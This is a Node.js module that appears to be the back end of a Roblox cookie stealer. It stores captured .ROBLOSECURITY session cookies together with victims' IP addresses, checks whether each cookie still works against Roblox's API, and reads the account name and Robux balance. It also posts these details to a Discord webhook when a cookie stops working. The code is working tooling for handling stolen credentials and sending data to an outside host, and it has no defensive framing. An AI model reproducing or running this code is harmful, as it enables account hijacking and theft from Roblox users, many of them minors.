import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const DATA = path.join(ROOT, 'data');
const CAPTURES = path.join(DATA, 'captures.jsonl');
const STATE = path.join(DATA, 'state.json');
const LOCK = path.join(DATA, '.state.lock');

fs.mkdirSync(DATA, { recursive: true });

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function acquire() {
  for (let i = 0; i < 200; i++) {
    try { fs.closeSync(fs.openSync(LOCK, 'wx')); return; } catch { await sleep(50); }
  }
  throw new Error('state lock timeout');
}
const release = () => { try { fs.unlinkSync(LOCK); } catch {} };

export function readCaptures() {
  if (!fs.existsSync(CAPTURES)) return [];
  return fs.readFileSync(CAPTURES, 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l));
}

export function appendCapture(entry) {
  fs.appendFileSync(CAPTURES, JSON.stringify(entry) + '\n');
}

export function writeCaptures(list) {
  const tmp = CAPTURES + '.tmp';
  fs.writeFileSync(tmp, list.map((e) => JSON.stringify(e)).join('\n') + (list.length ? '\n' : ''));
  fs.renameSync(tmp, CAPTURES);
  fs.chmodSync(CAPTURES, 0o600);
}

export function readState() {
  try { return JSON.parse(fs.readFileSync(STATE, 'utf8')); } catch { return {}; }
}

async function writeState(s) {
  const tmp = STATE + '.tmp';
  fs.writeFileSync(tmp, JSON.stringify(s, null, 0));
  fs.renameSync(tmp, STATE);
}

export async function updateState(id, patch) {
  await acquire();
  try {
    const s = readState();
    s[id] = { ...(s[id] || {}), ...patch };
    await writeState(s);
  } finally { release(); }
}

export async function dropState(ids) {
  await acquire();
  try {
    const s = readState();
    for (const id of ids) delete s[id];
    await writeState(s);
  } finally { release(); }
}

export async function checkCookie(token) {
  try {
    const r = await fetch('https://users.roblox.com/v1/users/authenticated', {
      headers: { cookie: `.ROBLOSECURITY=${token}` },
      signal: AbortSignal.timeout(10000),
    });
    if (r.status === 401 || r.status === 403) return { state: 'dead', status: r.status };
    if (!r.ok) return { state: 'unknown', status: r.status };

    const u = await r.json();
    let robux = null;
    try {
      const b = await fetch(`https://economy.roblox.com/v1/users/${u.id}/currency`, {
        headers: { cookie: `.ROBLOSECURITY=${token}` },
        signal: AbortSignal.timeout(10000),
      });
      if (b.ok) robux = (await b.json()).robux;
    } catch {}
    return { state: 'live', name: u.name, userId: u.id, robux };
  } catch {
    return { state: 'unknown' };
  }
}

export async function notify(text) {
  const url = process.env.DISCORD_WEBHOOK_URL;
  if (!url) return;
  await fetch(url, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ username: 'Roblox cookie', content: text }),
  }).catch(() => {});
}

// check + persist + fire the death webhook exactly once per transition
export async function applyCheck(entry) {
  const prev = readState()[entry.id] || {};
  const res = await checkCookie(entry.token);
  const patch = { state: res.state, lastChecked: new Date().toISOString() };

  if (res.state === 'live') {
    patch.name = res.name;
    patch.userId = res.userId;
    patch.robux = res.robux;
    patch.deadSince = null;
    patch.deadNotified = false;
  }

  if (res.state === 'dead') {
    if (!prev.deadSince) patch.deadSince = new Date().toISOString();
    if (prev.state === 'live' && !prev.deadNotified) {
      patch.deadNotified = true;
      await notify(
        `**cookie died**\naccount: \`${prev.name || 'unknown'}\` (${prev.robux ?? '?'} R$)\n` +
        `ip: \`${entry.ip}\`\ncaptured: \`${entry.at}\`\nid: \`${entry.id}\``,
      );
    }
  }

  await updateState(entry.id, patch);
  return { ...res, ...patch };
}
